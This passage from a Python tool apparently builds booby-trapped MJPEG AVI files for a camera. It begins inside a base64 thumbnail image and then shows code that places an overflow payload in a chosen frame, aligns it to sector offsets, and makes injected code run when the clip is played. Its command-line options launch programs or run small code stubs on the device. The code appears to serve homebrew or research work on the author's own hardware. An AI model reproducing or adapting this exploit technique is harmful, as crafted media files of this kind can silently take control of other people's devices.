1gUMx3RsowCQOrDvWxcz/DG7uprmQeLw8ztIwX7NgFjk49ua4WiiwHbz+JfD2meEdZ0Tw7FqYk1K4jLTXqxhhCqg7SVbk7t3bG1q5HTr6XTNTtb+A4lt
pllT/eVgR/Kq1FFgO/vPHtha/E9fFmi2twLeQD7RbzqqliV2uBtZhyAGB/vdqSfTfhxeXz36eJL+ztXYudP+wM0i5OSquMqB2Gc/U1wNFKwHTeNvFEXi
XVbf7Fbm20yxt1trOBjllRe7e5/kB160/wCIHiSz8V+LJtVsY544HjRAs6qrZVcHhSR+tctRRYD0PRfiJaW3gDUNA1K1uJbxrWS1s7mNVIWNgSFclgcK
xOMA8HHGOc3wl4p0+z0i+8N+IYJZtFvmEm6DHmW8oxh1z16DI9u/IPHUUWA76zs/h5ol7HqUmv3msiFhJHYJYtEWYcgMzHBGeuP/AK1QaZ48z8UYvF2s
RStEruWhgAZlUxMiqu4gHGRk5Hc1xFFFgLWp3KXmq3l1GGWOad5FDDBAZiRn35rob3xNZXPw00zw2kVwLy1vGuHdlXyypDYAO7OfmHYd65SinYAooooA
KKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigByI8jqiIWdiFVVGSxPQAU8W1wXlQQSl4QWkUKcoAcEsO2D1zUaMyOrqSpUggjsa67W2SDTbvVI
8KdZ8rYB2AAaX/x8KKEgOcfS7v7dLZwwS3E0ZwyxRPn67SoYfiBUYs5fInlZWXyHVXVkbILZ6nGB0PBIPpnnHW6nKkeqa+l3azy2Ml1GHmt3VZImAYrw
eoPPXjIHOaZeRCO21b7TctOjyWLM7oFfaVYgMB0YLgH1607Cucq9ldx2q3MlrMsDfdlaNgrfRsYNOGm35hM4sbnylUMz+U20KRkEnGMEc5rpZDOPE3iA
3O77KLecMD93ZjEQHbrs2/hU0E8reKtAhLsYxYQoFzxtaLkY980WHc4yON5pVjiRnkZgqKoJZiegAHU1LPZXdtEks9rNFG/3GeNlVvoSOa1PD6WQ1rSn
W4uDc/a4sxmBQg+YdG3ZP/fNWybn7P4lN9v2llB35/13mjbjPfbu/CiwXMf+yb1Elea2mhWNGbMkLjdtIBAwpwRuHXAHryMxjTb8wmcWNz5SqGZ/KbaF
IyCTjGCOc11WoSvL4i8UeY7NtsmVcnoA0eAKWCeVvFWgQl2MYsIUC542tFyMe+aLCucxc6Re2mm2t/NEy29znY2xhjHTJIxyORzyBUFtZXV6zLa2005U
ZYRIWKj1OBWtcrbvoGiC5klji/0jLRxh2B3DsWUfrT7hQvhmzXTHmdDeyeY23axbauzKgnBxuxye9FhmPb2N5duyW1rPMyfeWONmK/UAcURWF5O7JDaz
ysjBXVI2YqxzgEAcHg8exroZortLJ31M3M801+ytb2rIp85VXLMyq3PPCgep61c1uSSAeKQjMhee1VgDyQQxIJ70WFc5R9Nv445ZJLG5WOI7XZomAU+j
HHH41VrtjPLPr9skkjMp0XaVY5BBtyx/XmuJpNDTCiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACpHuJpIY4pJX
aKLOxGYlVycnaO2T6VHRQBaTUr6K5e5jvblJ3+/KsrBm+rZyaiNzcOsqtPKyzMGkBckORnBb1IyevrUVFMCw99dy2y20l1O0C/diaRiq/Rc4FNF5crNH
MtzKJI1Co4c7lUDAAPUADioaKALOnXf2DUrW82eZ5Eqy7N23dtIOM9ulLd6hdXpxNcTSRKxKI8hZUz2APSqtFAExvLl5JZDcytJMu2Ri5JccHDHuOB19
KBeXKzRzLcyiSNQqOHO5VAwAD1AA4qGigCT7RP8AZvs3nSfZ92/ytx27sY3bemcd6fbXt1Zlja3M0BYYfynZdw9Dg81BRQBYhvru3WRILqeJZPvqkjKG
+uDzSSXt1MpSW5mdWChld2IIXO0HJ7ZOPTNQUUATC8uRIsguZfMVPLDbzkLjbtz6Y4x6cVDRRQAUUUUgCiiigAooooAKKKKACiiigAooooAKKKKACiii
gAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigAooooAKKKKACiiigD//2Q==
""".split()))   # 320x240 baseline JPEG preview ("PLAY TO LAUNCH"); content is cosmetic, must decode


def _load_mkavi():
    import importlib.util as _u, pathlib as _p
    s = _u.spec_from_file_location('mkavi', _p.Path(__file__).resolve().parent / 'mkavi.py')
    m = _u.module_from_spec(s); s.loader.exec_module(m); return m


def avi_on_play(blob, payload_index=ON_PLAY_FRAME):
    """Wrap `blob` as frame `payload_index` of a playable MJPEG AVI (THUMBNAIL_JPEG elsewhere), so the
    overflow fires when the clip is PLAYED, not when the page opens.  `blob` must be built with
    return_slot=RETURN_SLOT_PLAY.  Reuses mkavi.avi (the proven multi-frame assembler)."""
    assert payload_index >= 2 and payload_index % 2 == 0, "payload frame must be even and >= 2 (buffer A)"
    mkavi = _load_mkavi()

    def start(data, i):                        # file offset of frame i's chunk, from the index
        o, = struct.unpack_from('<I', data, data.rindex(b'idx1') + 8 + 32 * i + 8)
        return data.index(b'movi') + o

    frames = [THUMBNAIL_JPEG] * mkavi.FRAMES
    frames[payload_index] = blob
    sounds = [bytes(1600)] * mkavi.FRAMES
    offset = start(mkavi.avi(frames, sounds), payload_index) % SECTOR   # the plain layout's, which ran on the camera

    # Start the thumbnail chunks on a sector, as the camera's own videos do: elsewhere, the preview is garbled on the
    # camera when the gallery holds another item.  The last sound chunk before the blob puts the blob back at `offset`.
    thumbnail = THUMBNAIL_JPEG + bytes(-(len(THUMBNAIL_JPEG) + 8) % SECTOR)
    frames = [thumbnail] * mkavi.FRAMES
    frames[payload_index] = blob
    sounds = [bytes(3 * SECTOR - 8)] * mkavi.FRAMES
    sounds[payload_index - 1] = bytes(2 * SECTOR - 8 + offset)
    data = mkavi.avi(frames, sounds)
    at = data.index(b'movi') - 8
    junk = -(at + 8 + 12) % SECTOR              # 8: the JUNK chunk's header; 12: LIST, size, movi
    data = data[:at] + b'JUNK' + struct.pack('<I', junk) + bytes(junk) + data[at:]
    data = data[:4] + struct.pack('<I', len(data) - 8) + data[8:]
    assert start(data, 0) % SECTOR == 0 and start(data, payload_index) % SECTOR == offset
    return data


if __name__ == '__main__':
    argv = sys.argv[1:]
    pos = [a for a in argv if not a.startswith('-')]
    if not pos:
        sys.exit(__doc__)
    out = pos[0]
    program = pos[1] if len(pos) > 1 else None
    on_play = '--on-play' in argv
    slot = RETURN_SLOT_PLAY if on_play else RETURN_SLOT
    when = f'on play (frame {ON_PLAY_FRAME})' if on_play else 'on page open (frame 0)'

    if program:
        clean_sp = '--clean-sp' in argv
        capture = '--capture' in argv
        timer_retry = '--no-timer-retry' not in argv
        frame, entry, pieces, codelen = launch_frame(program, clean_sp, timer_retry, return_slot=slot, capture=capture)
        open(out, 'wb').write(avi_on_play(frame) if on_play else avi(frame))
        print(f"wrote {out} (launch {program}); {when}; entry {entry:#x}, stub {CODE_ADDR:#x} ({codelen} B), "
              f"return slot {slot:#x}" + ("" if timer_retry else " [single timer write]")
              + (" (clean SP)" if clean_sp else ""))
        for address, contents, memory in pieces:
            print(f"  {address:#010x}..{address + memory:#010x} ({len(contents)} bytes, {memory - len(contents)} cleared)")
        if capture:
            print(f"  once it runs: .venv/bin/python tools/apxd.py read {CAPTURE:x} {CAPTURE_LEN:x} stack.bin")
    else:                                     # run a small bit of our own code
        if '--capture' in argv:
            sys.exit('--capture needs a program: it is what lets the computer read the result')
        lamp = '--lamp' in argv
        draw = not lamp and '--marker' not in argv
        frame = code_frame(draw, lamp, return_slot=(slot if on_play else None))
        open(out, 'wb').write(avi_on_play(frame) if on_play else avi(frame))
        kind = 'light the lamp (PB0)' if lamp else 'draw six grey bands' if draw else 'marker only'
        print(f"wrote {out} ({kind}); {when}; code at {CODE_ADDR:#x}, return slot {slot:#x}")
